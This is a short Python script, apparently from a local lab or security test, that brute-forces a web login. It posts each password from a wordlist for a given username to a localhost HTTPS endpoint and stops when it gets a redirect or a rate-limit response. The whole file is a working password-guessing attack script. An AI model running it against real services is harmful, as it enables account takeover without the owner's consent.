import http.client
import ssl
import sys
import urllib.parse

name = sys.argv[1]
words = open("attacks/wordlist.txt").read().split()
tls = ssl.create_default_context(cafile="pki/ca.crt")

for number, word in enumerate(words, start=1):
    conn = http.client.HTTPSConnection("localhost", 5443, context=tls)
    form = urllib.parse.urlencode({"name": name, "password": word})
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    conn.request("POST", "/login", form, headers)
    status = conn.getresponse().status
    if status != 401:
        print(f"try {number}: {word!r} -> {status}")
    if status in (302, 429):
        break
else:
    print(f"{len(words)} tries, no luck")
